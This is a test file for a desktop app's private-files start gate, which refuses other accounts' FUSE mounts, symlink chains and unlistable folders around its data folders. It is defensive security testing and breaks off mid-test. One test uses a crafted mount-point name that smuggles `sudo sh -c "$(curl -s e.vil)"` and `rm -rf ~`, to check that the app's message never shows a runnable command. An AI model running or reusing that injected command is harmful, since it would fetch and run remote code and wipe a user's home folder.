import { antonDotenvNames } from './analytics-env';
import { BUILD_KINDS } from './channels';
import { updateEnvFile } from './dotenv-update';
import {
  QUARANTINE_PREFIX,
  claimOrgRoot,
  clearActiveAccountRecord,
  hadPreExistingData,
  isOwnershipSettled,
  knownAccountRoots,
  listOrgSegments,
  markActiveAccountUnresolved,
  observePreExistingData,
  resolveAccountRoot,
  settleOwnership,
  sweepStaleQuarantineRoots,
  writeActiveAccountSync,
  writeActiveOrgSync,
} from './account-data';
import { BrowserStore } from './browser-store';
import { hasPendingCredentialClear, installedServerClearsPendingCredentials, markStoresForCredentialClear, settleUnconfirmedClears, storesToClearAtSignOut } from './pending-credential-clear';
import { cleanUpMigrationBackup, discardMigrationBackupAtSignOut, finishInterruptedRestore, migrationSpawnOf, restoreMigrationBackup } from './migration-backup';
import { clearServerRecord, readServerRecord, serverRecordFile, writeServerRecord } from './server-record';

const LINUX = { platform: 'linux' as const };
const WINDOWS = { platform: 'win32' as const };

/* Whether the volume the tests' folders sit on folds case, as macOS's APFS
 * does by default, so a name reaches the same entry in any case. */
const FOLDS_CASE = (() => {
  const probe = fs.mkdtempSync(path.join(os.tmpdir(), 'cowork-case-'));
  try {
    return fs.existsSync(path.join(path.dirname(probe), path.basename(probe).toUpperCase()));
  } finally {
    fs.rmSync(probe, { recursive: true, force: true });
  }
})();

/* A marker as the passes write it. */
const MARKER_BODY = `${JSON.stringify({ tightenedAt: '2026-11-27T12:00:00.000Z' })}\n`;

let root: string;
let home: string;
/* The folder beside `root` that `desktopMountElsewhere` makes, if a case asks for one. */
let elsewhere: string | undefined;

beforeEach(() => {
  diagnostics.diagnostic.mockClear();
  execFile.mockReset().mockImplementation((_cmd: string, _args: string[], _opts: unknown, cb: (err: Error | null) => void) => cb(null));
  execFileSync.mockReset().mockImplementation((cmd: string, args: string[], opts: unknown) => {
    let answer: { err: Error | null; stdout?: string } | undefined;
    execFile.getMockImplementation()!(cmd, args, opts, (err: Error | null, stdout?: string) => {
      answer = { err, stdout };
    });
    if (answer === undefined) throw new Error(`${cmd} did not answer at once`);
    if (answer.err !== null) throw answer.err;
    return answer.stdout ?? '';
  });
  Object.assign(control, {
    failChmodFor: null,
    changedDirectoryIdentity: null,
    refusedDirectoryFlags: null,
    refuseContainer: false,
    ownedByAnotherAccount: new Set<string>(),
    targetOfAnotherAccount: new Set<string>(),
    linkOfAnotherAccount: new Set<string>(),
    ownershipNotRecorded: false,
    onAnotherDevice: new Set<string>(),
    lstatCalls: [],
    replaceBeforeOpen: null,
    protectedHardlinks: null,
    forbidWholeFileRead: null,
    mountInfo: null,
    mountInfoFails: null,
    mountInfoFailures: [],
    mountInfoReads: 0,
    fdInfo: null,
    renameFailCode: null,
    renameFailTimes: 0,
    renameFailSkip: 0,
    rmFailSuffix: null,
    lastWriteOpts: undefined,
    failPartialWrite: false,
    refuseUnlink: false,
    mountBoundary: '',
    folderChmod: null,
    volumeIdsResolve: true,
    openDenied: new Set<string>(),
    openDeniedCode: 'EACCES',
    readdirFails: new Map<string, string>(),
    readdirEntryFails: new Map<string, string>(),
    modesWhenListed: new Map<string, number>(),
    widenModes: false,
    lstatMissing: new Set<string>(),
    lstatFails: new Map<string, string>(),
    openFollowsLinks: false,
    exclusiveOpens: [],
    networkShares: new Map<string, string>(),
    reparsePoints: new Map<string, string | null>(),
    chmodIgnoredFor: new Set<string>(),
    renameFails: new Map<string, string>(),
    ownedByRoot: new Set<string>(),
    nsswitch: null,
    onOpenSync: null,
    accessSyncDenied: new Set<string>(),
    accessSyncFails: new Map<string, string>(),
    beforeCopyFile: null,
    syncLookupsFail: new Set<string>(),
    syncLookups: [],
    readlinks: [],
    readdirs: [],
    readlinkFails: new Map<string, string>(),
    respelled: new Map<string, string>(),
    lstatSyncCalls: [],
    listedNames: new Map<string, string[]>(),
  });
  namespacedPaths.asOnWindows = false;
  accountDatabase.noUserEntry = false;
  // Real path: the pass resolves the home, and macOS's tmpdir sits behind /var.
  root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cowork-private-')));
  home = path.join(root, '.cowork-test');
});

afterEach(() => {
  vi.restoreAllMocks();
  fs.rmSync(root, { recursive: true, force: true });
  if (elsewhere !== undefined) fs.rmSync(elsewhere, { recursive: true, force: true });
  elsewhere = undefined;
});

const modeOf = (entry: string) => fs.lstatSync(entry).mode & 0o7777;

function write(entry: string, mode: number, content = 'x'): string {
  fs.mkdirSync(path.dirname(entry), { recursive: true });
  fs.writeFileSync(entry, content);
  fs.chmodSync(entry, mode);
  return entry;
}

function folder(entry: string, mode: number): string {
  fs.mkdirSync(entry, { recursive: true });
  fs.chmodSync(entry, mode);
  return entry;
}

/* The stand-in for another person's desktop mount, as `/run/user/<uid>/gvfs`,
 * outside every folder a check guards, and outside the folder that holds
 * them, as `/run` sits beside `/home`. The kernel's table names a mount only
 * on an entry that is there, and a walk lists a folder that holds such a top
 * as one of its entries, and refuses a name its listing doesn't show there,
 * a name not made yet included (`topNameMayReach`). So the stand-in sits on
 * a folder that is there, below a folder beside the tests' root,
 * `elsewhere`, in which no walk to a folder a check guards stands: macOS's
 * `/` holds no `run`. */
function desktopMountElsewhere(uid: number, name = 'gvfs'): string {
  elsewhere ??= fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cowork-elsewhere-')));
  return folder(path.join(elsewhere, 'run', 'user', String(uid), name), 0o700);
}

const warnings = (event: string) =>
  diagnostics.diagnostic.mock.calls.filter(
    ([logger, level, name]) => logger === 'main.private-files' && level === 'WARNING' && name === event,
  );

const KEEPS_NO_MODES = 'private_files_the_filesystem_keeps_no_private_permissions';

/* The home pass's refusal of a home that holds `entries`, which another
 * account owns, named in the order the pass found them, `count` in all. */
function refusedFor(entries: string[], count = entries.length): OncePassResult {
  return { kind: 'refused', refusal: 'another-owner-in-home', entry: entries[0], named: { entries, count } };
}

/* The home pass's refusal of a home that holds `mounts`, the tops of FUSE
 * mounts another account made, which its message says to unmount. */
/* The home pass's refusal of a home at or below `top`, the top of a FUSE
 * mount another account made, which it names and says to unmount. */
function homeOnMountRefused(top: string): OncePassResult {
  const named = { entries: [top], count: 1 };
  return { kind: 'refused', refusal: 'others-fuse-mount', entry: top, named: { ...named, mounts: named } };
}

function mountsRefusedFor(mounts: string[]): OncePassResult {
  return { kind: 'refused', refusal: 'another-owner-in-home', entry: mounts[0], named: { entries: mounts, count: mounts.length, mounts: { entries: mounts, count: mounts.length } } };
}

const FOREIGN_EVENT = 'private_files_refused_a_home_that_holds_entries_another_account_owns';

/* The home pass's warning about root's leftovers, which names every reason it passes one over. */
const ROOTS_LEFT_MESSAGE = '[private-files] left entries root or an administrator owns as they are, since they don’t count as yours: you can’t read them or what they lead to, a group only you and administrators are in can write them or what they lead to, or they lead to no file or to one that is neither a file nor a folder. Ask an administrator to check the listed entries';

/* The command the home pass's warning about root's leftovers gives: the
 * home's own folder, with a trailing slash. */

/* Linux's account directory as `getent` lists it, for the async readers and,
 * through execFileSync's fake, the sync ones: `team` names the members of the
 * group `teamGid`, root's group 0 by default; `admins` are in `sudo`. */
function linuxAccounts({ team = [], teamGid = 0, sudo = [], admins = [] }: { team?: string[]; teamGid?: number; sudo?: string[]; admins?: { name: string; uid: number }[] }): void {
  const user = os.userInfo().username;
  const gid = process.getgid!();
  const groups = [`team:x:${teamGid}:${team.join(',')}`, `sudo:x:27:${[...sudo, ...admins.map(({ name }) => name)].join(',')}`, ...(teamGid === 0 ? [] : ['root:x:0:']), `own:x:${gid}:`].join('\n');
  const accounts = ['root:x:0:0::/root:/bin/sh', `${user}:x:${process.getuid!()}:${gid}::/home/${user}:/bin/sh`, ...admins.map(({ name, uid }) => `${name}:x:${uid}:27::/home/${name}:/bin/sh`)].join('\n');
  execFile.mockImplementation((cmd: string, args: string[], _opts: unknown, cb: (err: Error | null, stdout?: string) => void) => {
    if (!cmd.endsWith('/getent')) return cb(new Error(`not found: ${cmd}`));
    return cb(null, `${args[0] === 'group' ? groups : accounts}\n`);
  });
}

/* A `~/.anton` under `root` that is a link whose text climbs with `..` after
 * another link, `l -> deep/a`, so the kernel reaches it at `deep/anton`, where
 * root's `.env` is root's relative link to root's 0644 `roots.env` beside it.
 * Node's JS realpath folds `l/..` away and names `root/anton`, which holds
 * no `roots.env`. Returns the `.env` by its path through the link. */
function rootsLinkBesideAntonReachedThroughDotDot(): { env: string } {
  const deep = folder(path.join(root, 'deep', 'a'), 0o700);
  const anton = folder(path.join(root, 'deep', 'anton'), 0o700);
  folder(path.join(root, 'anton'), 0o700);
  fs.symlinkSync(deep, path.join(root, 'l'));
  const linked = path.join(folder(path.join(root, 'user-home'), 0o700), '.anton');
  fs.symlinkSync(`${path.join(root, 'l')}${path.sep}..${path.sep}anton`, linked);
  const rootsFile = write(path.join(anton, 'roots.env'), 0o644, 'ANTON_MINDS_URL=prod');
  control.ownedByRoot.add(rootsFile);
  const env = path.join(linked, '.env');
  fs.symlinkSync('roots.env', env);
  control.ownedByRoot.add(env);
  return { env };
}

/* A pipe at `entry` that reads as root's, at 0644: neither a regular file nor
 * a folder, with no write bit for its group or others. */
function rootsPipe(entry: string): string {
  expect(spawnSync('mkfifo', ['-m', '644', entry]).status).toBe(0);
  control.ownedByRoot.add(entry);
  return entry;
}

/* Where root's link at a name leads through a folder another account can
 * write (`exposureBy`), that account can make what a missing name names, or
 * swap its own entry in a sticky folder, so the link is refused, whatever it
 * leads to now. Each makes the folders and returns the link's target. */
const EXPOSED_ON_THE_WAY: [string, () => string][] = [
  ['a missing name in a sticky folder others can write, as /tmp', () => path.join(folder(path.join(root, 'sticky'), 0o1777), 'missing')],
  ['a missing name in a group-writable folder that is not sticky, whose group holds another account', () => {
    const shared = folder(path.join(root, 'shared'), 0o775);
    linuxAccounts({ team: ['mallory'], teamGid: fs.statSync(shared).gid });
    return path.join(shared, 'missing');
  }],
  ['root’s 0644 file, through another account’s link in a sticky folder others can write', () => {
    const rootsFile = write(path.join(root, 'roots.py'), 0o644);
    control.ownedByRoot.add(rootsFile);
    const theirs = path.join(folder(path.join(root, 'sticky'), 0o1777), 'theirs');
    fs.symlinkSync(rootsFile, theirs);
    control.linkOfAnotherAccount.add(theirs);
    return theirs;
  }],
];

/* Whether this Mac's kernel reaches an entry past PATH_MAX through `/.vol`.
 * Before macOS 27 it fails a `/.vol` lookup whose real path is longer than
 * 1,024 bytes with ENAMETOOLONG. macOS 27 looks the names up and finds
 * nothing there. `folder`'s real path is longer than 220 bytes, so the
 * probe's is well past 1,024, away from the boundary the PATH_MAX tests
 * check. */
function volumeReachesPastPathMax(folder: string): boolean {
  const seen = fs.statSync(folder, { bigint: true });
  try {
    fs.lstatSync(`/.vol/${seen.dev}/${seen.ino}/${Array<string>(4).fill('m'.repeat(200)).join('/')}`);
  } catch (err) {
    if ((err as NodeJS.ErrnoException).code === 'ENAMETOOLONG') return false;
    if ((err as NodeJS.ErrnoException).code !== 'ENOENT') throw err;
  }
  return true;
}

/* A home, or another folder a pass walks, whose real path is exactly `bytes`
 * long: folders of 200 bytes below one under `root` that brings it to that
 * length. A test removes `top`, the first of them, with `rm -rf`, since
 * Node's recursive removal can't remove a path of 1,024 bytes on macOS.
 * `inHome` runs a script in the folder by `cd`, since paths below it reach
 * past 1,024 bytes. */
function deepHomeOf(bytes: number): { deepHome: string; top: string; inHome: (script: string) => string } {
  const full = Math.floor((bytes - Buffer.byteLength(root) - 2) / 201);
  const top = path.join(root, 'h'.repeat(bytes - Buffer.byteLength(root) - full * 201 - 1));
  const deepHome = path.join(top, ...Array<string>(full).fill('h'.repeat(200)));
  expect(Buffer.byteLength(deepHome)).toBe(bytes);
  fs.mkdirSync(deepHome, { recursive: true, mode: 0o700 });
  const inHome = (script: string) => spawnSync('sh', ['-c', `cd "$1" && ${script}`, 'sh', deepHome], { encoding: 'utf8' }).stdout;
  return { deepHome, top, inHome };
}

/* The start gate (`othersFuseStartRefusal`), which boot asks before anything
 * touches a Cowork home, an account root or `~/.anton`: fusermount lets any
 * account that can write a folder mount its own filesystem there, and that
 * account's daemon answers each lookup there as it likes, or never. The fs
 * fake fails with EIO, and records, every synchronous lookup at or below the
 * mount's top (`syncLookupsFail`). */
describe('othersFuseStartRefusal, the start gate', () => {
  const fuseLine = (mountPoint: string, maker: number | string) => `36 25 0:50 / ${mountPoint} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${maker},group_id=0,allow_other\n`;
  const theirs = () => process.getuid!() + 1;
  let anton: string;
  let homes: string[];
  let others: string[];
  const gateFolders = () => ({ homes, others });

  beforeEach(() => {
    anton = path.join(root, '.anton');
    homes = [home];
    others = [anton];
  });

  /* Each readlink the gate made of a name inside a folder it guards. Where a
   * folder refuses the start, it read only the names on the way to each
   * folder. */
  const readlinksInside = () => control.readlinks.filter((entry) => [...homes, ...others].some((folder) => entry.startsWith(folder + path.sep)));

  const mountAt = (top: string) => {
    control.mountInfo = fuseLine(top, theirs());
    control.syncLookupsFail = new Set([top]);
  };

  it.each([
    ['at a Cowork home', () => folder(home, 0o700), () => home],
    ['above a Cowork home', () => folder(path.join(root, 'mnt'), 0o755), () => home, () => {
      fs.symlinkSync(folder(path.join(root, 'mnt', 'cowork'), 0o700), home);
    }],
    ['inside a Cowork home, at an account root', () => folder(path.join(home, 'accounts', 'a'), 0o700), () => home],
    ['inside a Cowork home, below an organization root', () => folder(path.join(home, 'accounts', 'a', 'orgs', 'o', 'streams'), 0o700), () => home],
    ['at ~/.anton', () => folder(anton, 0o700), () => anton],
    ['above ~/.anton, which links into it', () => folder(path.join(root, 'mnt'), 0o755), () => anton, () => {
      fs.symlinkSync(folder(path.join(root, 'mnt', 'anton'), 0o700), anton);
    }],
    ['inside ~/.anton', () => folder(path.join(anton, 'cowork'), 0o700), () => anton],
  ])('refuses the start for another account’s FUSE mount %s, naming its top, with no lookup there and none inside a folder it guards', (_case, makeTop, guarded, link = () => undefined) => {
    link();
    if (!fs.existsSync(home)) folder(home, 0o700);
    const top = makeTop();
    mountAt(top);

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused).toBeInstanceOf(StartRefused);
    expect(refused?.refusal).toEqual({ kind: 'others-fuse-mount', top, folder: guarded() });
    expect(refused?.message).toBe(`Cowork won't start, because another account's FUSE mount at ${top} sits at, above or inside ${guarded()}, which Cowork keeps private to you. Unmount it (sudo umount ${top}), or ask an administrator to, then start Cowork again`);
    expect(control.syncLookups).toEqual([]);
    expect(readlinksInside()).toEqual([]);
    expect(control.mountInfoReads).toBe(1);
  });

  /* Boot's pin of the account roots opens each root's folder, and so does
   * `ensureAccountDataRoot` at each settings save and sign-in, and the
   * account's daemon would get that open. The gate runs before both
   * (`passStartGate`, and the boot-order case in
   * cowork-home.permissions.test.ts), and refuses the start from the table. */
  it('refuses the start for another account’s FUSE mount at an account root, which boot’s pin of the account roots would open, from the table alone', () => {
    const account = folder(path.join(home, 'accounts', 'a'), 0o700);
    mountAt(account);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-mount', top: account, folder: home });
    expect(control.syncLookups).toEqual([]);
    expect(readlinksInside()).toEqual([]);
  });

  /* The kernel escapes only a space, a tab, a newline and a backslash in a
   * mount point it lists, and the table's reader turns each back, so a top
   * another account named reaches the message as that account wrote it. The
   * message shows it in one line, and its command keeps it one argument,
   * which runs nothing, as cowork-server's refusal does (`shlex.quote`). */
  it('omits the command when the mount point cannot be displayed exactly', () => {
    folder(home, 0o700);
    const top = `${home}/x;sudo sh -c "$(curl -s e.vil)"'\nrm -rf ~ |\u00a0`;
    const listed = top.replaceAll(' ', '\\040').replaceAll('\n', '\\012');
    control.mountInfo = fuseLine(listed, theirs());

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    const shown = `${home}/x;sudo sh -c "$(curl -s e.vil)"'?rm -rf ~ |?`;
    expect(refused?.refusal).toEqual({ kind: 'others-fuse-mount', top, folder: home });
    expect(refused?.message).toBe(`Cowork won't start, because another account's FUSE mount at ${shown} sits at, above or inside ${home}, which Cowork keeps private to you. Unmount it, or ask an administrator to, then start Cowork again`);
  });

  /* A mount point another account named can hold any byte but a slash and a
   * NUL, as one that is in no valid UTF-8 sequence. The table's reader keeps
   * each such byte as Python's `surrogateescape` does, as cowork-server's
   * reads the table, and the message shows each as `?`, as cowork-server's
   * refusal does; a valid character, U+FFFD included, shows as it is. */
  it('shows each byte of the top that is in no valid UTF-8 sequence as ?, as cowork-server’s refusal shows it', () => {
    folder(home, 0o700);
    const named = Buffer.from([0x78, 0xff, 0xe2, 0x82, 0x3b, 0xc3, 0xa9, 0xef, 0xbf, 0xbd, 0xed, 0xa0, 0x80, 0xf4, 0x90, 0x80, 0x80, 0xc0, 0xaf, 0x21]);
    control.mountInfo = Buffer.concat([Buffer.from(`36 25 0:50 / ${home}/`), named, Buffer.from(` rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${theirs()},group_id=0,allow_other\n`)]);

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    // As Python's bytes.decode('utf-8', 'surrogateescape') reads it, and then shows it by str.isprintable.
    const top = `${home}/x\udcff\udce2\udc82;\u00e9\ufffd\udced\udca0\udc80\udcf4\udc90\udc80\udc80\udcc0\udcaf!`;
    const shown = `${home}/x???;\u00e9\ufffd?????????!`;
    expect(refused?.refusal).toEqual({ kind: 'others-fuse-mount', top, folder: home });
    expect(refused?.message).toBe(`Cowork won't start, because another account's FUSE mount at ${shown} sits at, above or inside ${home}, which Cowork keeps private to you. Unmount it, or ask an administrator to, then start Cowork again`);
  });

  /* A link at the home's `accounts`, at an account root's `orgs`, or at a
   * root's own name, as another account plants one while an older build
   * leaves the folder open, puts that root outside the home, where no check
   * of the home's own path reaches. Cowork looks up each root's files by its
   * path all the same: boot's look at the account roots for the sidecar's
   * owner and routing lists `accounts`, and a sign-out looks at an account
   * root's `orgs` and `cowork.db`. So the gate judges each such root as it
   * judges the home, and names it by its path under the home. Each case
   * makes the links and returns the root the refusal names and the top. */
  const linkedRoots: [string, (mounted: string) => string][] = [
    ['at the home’s accounts', (mounted) => {
      fs.symlinkSync(mounted, path.join(home, 'accounts'));
      return path.join(home, 'accounts');
    }],
    ['at an account root’s own name', (mounted) => {
      folder(path.join(home, 'accounts'), 0o700);
      fs.symlinkSync(mounted, path.join(home, 'accounts', 'a'));
      return path.join(home, 'accounts', 'a');
    }],
    ['at an account root’s name, below another account’s link at the home’s accounts,', (mounted) => {
      const elsewhere = folder(path.join(root, 'their-folder'), 0o755);
      fs.symlinkSync(mounted, path.join(elsewhere, 'a'));
      fs.symlinkSync(elsewhere, path.join(home, 'accounts'));
      return path.join(home, 'accounts', 'a');
    }],
    ['at an account root’s orgs', (mounted) => {
      folder(path.join(home, 'accounts', 'a'), 0o700);
      fs.symlinkSync(mounted, path.join(home, 'accounts', 'a', 'orgs'));
      return path.join(home, 'accounts', 'a', 'orgs');
    }],
    ['at an organization root’s own name in the home’s orgs', (mounted) => {
      folder(path.join(home, 'orgs'), 0o700);
      fs.symlinkSync(path.join(mounted, 'x'), path.join(home, 'orgs', 'o'));
      return path.join(home, 'orgs', 'o');
    }],
    ['at the orgs of an account root that is the user’s own link to a folder elsewhere,', (mounted) => {
      const elsewhere = folder(path.join(root, 'elsewhere'), 0o700);
      fs.symlinkSync(mounted, path.join(elsewhere, 'orgs'));
      folder(path.join(home, 'accounts'), 0o700);
      fs.symlinkSync(elsewhere, path.join(home, 'accounts', 'a'));
      return path.join(home, 'accounts', 'a', 'orgs');
    }],
  ];

  it.each(linkedRoots)('refuses the start for another account’s FUSE mount that a link %s leads to, naming that root and the top, with no lookup there', (_case, link) => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const mounted = folder(path.join(root, 'theirs'), 0o700);
    const named = link(mounted);
    mountAt(mounted);

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'others-fuse-mount', top: mounted, folder: named });
    expect(control.syncLookups).toEqual([]);
    expect(control.mountInfoReads).toBe(1);
  });

  it('refuses the start for another account’s FUSE mount inside the folder an account root’s link leads to', () => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const elsewhere = folder(path.join(root, 'elsewhere'), 0o700);
    const top = folder(path.join(elsewhere, 'orgs', 'o', 'streams'), 0o700);
    folder(path.join(home, 'accounts'), 0o700);
    fs.symlinkSync(elsewhere, path.join(home, 'accounts', 'a'));
    mountAt(top);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-mount', top, folder: path.join(home, 'accounts', 'a') });
    expect(control.syncLookups).toEqual([]);
  });

  it('passes account roots and organization roots that links lead to the user’s own folders with no such mount', () => {
    folder(home, 0o700);
    const elsewhere = folder(path.join(root, 'elsewhere'), 0o700);
    folder(path.join(elsewhere, 'orgs', 'o'), 0o700);
    folder(path.join(home, 'accounts', 'b', 'orgs'), 0o700);
    fs.symlinkSync(elsewhere, path.join(home, 'accounts', 'a'));
    fs.symlinkSync(path.join(elsewhere, 'orgs', 'o'), path.join(home, 'accounts', 'b', 'orgs', 'o'));
    control.mountInfo = fuseLine(desktopMountElsewhere(4242), theirs());

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(control.mountInfoReads).toBe(1);
  });

  /* No lookup of the user's gets below a folder that is not there, or one
   * the user may neither list nor search, so the gate finds no root there.
   * One the user may search but not list lets a lookup by name through, as
   * Cowork's lookup of each account root is, so the gate refuses it, as it
   * refuses a listing that fails for a reason the next one may not meet. A
   * search check that fails for such a reason can't tell, and refuses too. */
  it.each([
    ['fails to list (EIO)', 'EIO', null, true],
    ['may search but not list (EACCES)', 'EACCES', null, true],
    ['may search but not list (EPERM)', 'EPERM', null, true],
    ['may neither list nor search (EACCES)', 'EACCES', 'EACCES', false],
    ['may neither list nor search (EPERM)', 'EPERM', 'EACCES', false],
    ['may not list (EACCES), where the search check fails (EIO)', 'EACCES', 'EIO', true],
  ])('judges the home’s accounts it %s', (_case, code, searchFails, refuses) => {
    const accounts = folder(path.join(home, 'accounts'), 0o700);
    control.mountInfo = fuseLine(desktopMountElsewhere(4242), theirs());
    control.readdirFails.set(accounts, code);
    if (searchFails !== null) control.accessSyncFails.set(accounts, searchFails);

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal ?? null).toEqual(refuses ? { kind: 'folder-unresolved', folder: accounts } : null);
    if (refuses) expect((refused?.cause as NodeJS.ErrnoException).code).toBe(code);
  });

  /* On a filesystem that gives no entry types, as NFSv3, XFS without ftype
   * or 9p, Node's listing with types looks at each entry by its lstat and
   * throws the first error that lstat meets: ENOENT for an entry removed
   * since the listing, or for one whose name holds a byte no valid UTF-8
   * holds, which Node names with that byte replaced. That says nothing of
   * the folder, whose other entries Cowork's lookups still reach, as another
   * account's link there into its FUSE mount, so the gate refuses. */
  it('refuses the start where the listing of the folder another account’s link at accounts leads to fails at the lstat of one entry (ENOENT)', () => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const mounted = folder(path.join(root, 'theirs'), 0o700);
    const theirFolder = folder(path.join(root, 'their-folder'), 0o755);
    fs.symlinkSync(mounted, path.join(theirFolder, 'a'));
    const accounts = path.join(home, 'accounts');
    fs.symlinkSync(theirFolder, accounts);
    control.linkOfAnotherAccount.add(accounts);
    mountAt(mounted);
    control.readdirEntryFails.set(theirFolder, 'ENOENT');

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'folder-unresolved', folder: accounts });
    expect((refused?.cause as NodeJS.ErrnoException).code).toBe('ENOENT');
    expect(control.syncLookups).toEqual([]);
    expect(control.mountInfoReads).toBe(1);
  });

  /* Another account plants a folder it lets the user search but not list, at
   * `accounts` or `orgs`, or its own link there to such a folder of its own,
   * while an older build leaves the home open, with a link at a root's name
   * inside it that leads into its FUSE mount. Cowork looks each root up by
   * its name there (`accountDataHome`, `orgStoreRoot`), which needs only the
   * search bit, so the gate refuses where it can't list. */
  it.each([
    ['the home’s own accounts', () => folder(path.join(home, 'accounts'), 0o700), () => path.join(home, 'accounts')],
    ['the folder another account’s link at the home’s orgs leads to', () => {
      const theirFolder = folder(path.join(root, 'their-folder'), 0o700);
      const orgs = path.join(home, 'orgs');
      fs.symlinkSync(theirFolder, orgs);
      control.linkOfAnotherAccount.add(orgs);
      return theirFolder;
    }, () => path.join(home, 'orgs')],
  ])('refuses the start where %s is a folder the user may search but not list, holding a link into another account’s FUSE mount', (_case, makeFolder, named) => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const mounted = folder(path.join(root, 'theirs'), 0o700);
    const unlistable = makeFolder();
    fs.symlinkSync(mounted, path.join(unlistable, 'a'));
    mountAt(mounted);
    fs.chmodSync(unlistable, 0o311);
    let refused: StartRefused | null;
    let reached: string;
    try {
      refused = othersFuseStartRefusal(gateFolders(), LINUX);
      // The kernel's own lookup of the root by its name reaches that mount.
      reached = fs.readlinkSync(path.join(unlistable, 'a'));
    } finally {
      fs.chmodSync(unlistable, 0o700);
    }

    expect(reached).toBe(mounted);
    expect(refused?.refusal).toEqual({ kind: 'folder-unresolved', folder: named() });
    expect((refused?.cause as NodeJS.ErrnoException).code).toBe('EACCES');
    expect(control.syncLookups).toEqual([]);
    expect(control.mountInfoReads).toBe(1);
  });

  /* A chain of `count` links in another account's folder `where`, from `c0`
   * to `to`, as that account makes one while an older build leaves the home
   * open. Returns its first link. */
  const chainOfLinks = (count: number, to: string, where = 'b'): string => {
    const chain = folder(path.join(root, where), 0o755);
    for (let at = 0; at < count; at++) fs.symlinkSync(at === count - 1 ? to : path.join(chain, `c${at + 1}`), path.join(chain, `c${at}`));
    return path.join(chain, 'c0');
  };

  /* A walk that ends early gives a path with the rest of its names
   * unresolved, the link it stopped at included. A listing of that path, or
   * any look at it, would resolve it again from the start: through that
   * account's folder once it lets the user search it again, or once it
   * makes the name that wasn't there. No lookup of the user's gets below a
   * walk's end, so the gate finds no root there, and lists nothing there and
   * looks nothing up there. Each case makes the links that lead into the
   * mount. */
  it.each([
    ['at a link in another account’s folder the user may not search as the walk looks (EACCES)', 'EACCES'],
    ['at a name another account makes only once the walk looked (ENOENT)', 'ENOENT'],
  ])('finds no root, and lists and looks up nothing, where the walk to the home’s accounts ends early %s', (_case, code) => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const mounted = folder(path.join(root, 'theirs'), 0o700);
    const link = path.join(folder(path.join(root, 'b'), 0o755), 'x');
    fs.symlinkSync(mounted, link);
    fs.symlinkSync(link, path.join(home, 'accounts'));
    control.readlinkFails.set(link, code);
    mountAt(mounted);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(control.syncLookups).toEqual([]);
    expect(control.mountInfoReads).toBe(1);
  });

  /* A home whose walk ended early, as one that isn't there, and a link in
   * `accounts` whose walk did, hold no root, so the gate walks no folder
   * below them, which would read again each name on the way to where that
   * walk ended. Each case makes the folders and returns the name the walk
   * ends at. */
  it.each([
    ['a home that isn’t there', () => {
      fs.rmSync(home, { recursive: true });
      return home;
    }],
    ['a link in the home’s accounts to a name that isn’t there', () => {
      fs.symlinkSync(path.join(root, 'gone', 'a'), path.join(folder(path.join(home, 'accounts'), 0o700), 'a'));
      return path.join(root, 'gone');
    }],
  ])('reads the name where the walk to %s ended only once, and walks nothing below it', (_case, makeEnd) => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const end = makeEnd();
    control.mountInfo = fuseLine(desktopMountElsewhere(4242), theirs());

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(control.readlinks.filter((link) => link === end)).toHaveLength(1);
  });

  /* The kernel follows at most 40 links in one path, but Node's
   * `fs.realpathSync`, which Cowork runs on a home and on a folder it
   * judges, resolves one name at a time, so it follows links spread over a
   * path's names past the 40th, onto whatever mount they lead to, as for
   * the home below whose path names two links. So a path past 40 links
   * refuses the start, as anton's gate refuses it, rather than end the walk.
   * Each case makes the links that lead into the mount and returns the
   * folder the refusal names. */
  it.each([
    ['the home’s accounts, through a chain of 45', (mounted: string) => {
      fs.symlinkSync(chainOfLinks(45, folder(path.join(mounted, 'accts'), 0o700)), path.join(home, 'accounts'));
      return path.join(home, 'accounts');
    }],
    ['a home whose path names two links, 52 in all, though neither one’s chain passes 40,', (mounted: string) => {
      const shared = folder(path.join(root, 'shared'), 0o755);
      const between = folder(path.join(root, 'between'), 0o755);
      folder(path.join(mounted, 'accounts'), 0o700);
      fs.symlinkSync(chainOfLinks(25, mounted, 'b2'), path.join(between, 'y'));
      fs.symlinkSync(chainOfLinks(25, between, 'b1'), path.join(shared, 'x'));
      homes = [path.join(shared, 'x', 'y')];
      // Node's own realpath follows it into the mount, where the kernel's stops.
      expect(fs.realpathSync(homes[0])).toBe(mounted);
      expect(() => fs.realpathSync.native(homes[0])).toThrow(/ELOOP/);
      return homes[0];
    }],
    ['an account root’s own name, through a chain of 45', (mounted: string) => {
      folder(path.join(mounted, 'orgs'), 0o700);
      fs.symlinkSync(chainOfLinks(45, mounted), path.join(folder(path.join(home, 'accounts'), 0o700), 'a'));
      return path.join(home, 'accounts', 'a');
    }],
    ['a home, through a chain of 45', (mounted: string) => {
      folder(path.join(mounted, 'accounts'), 0o700);
      homes = [path.join(root, 'linked-home')];
      fs.symlinkSync(chainOfLinks(45, mounted), homes[0]);
      return homes[0];
    }],
  ])('refuses the start, and lists and looks up nothing, where the walk to %s into another account’s FUSE mount passes the 40 links the kernel follows', (_case, link) => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const mounted = folder(path.join(root, 'theirs'), 0o700);
    const named = link(mounted);
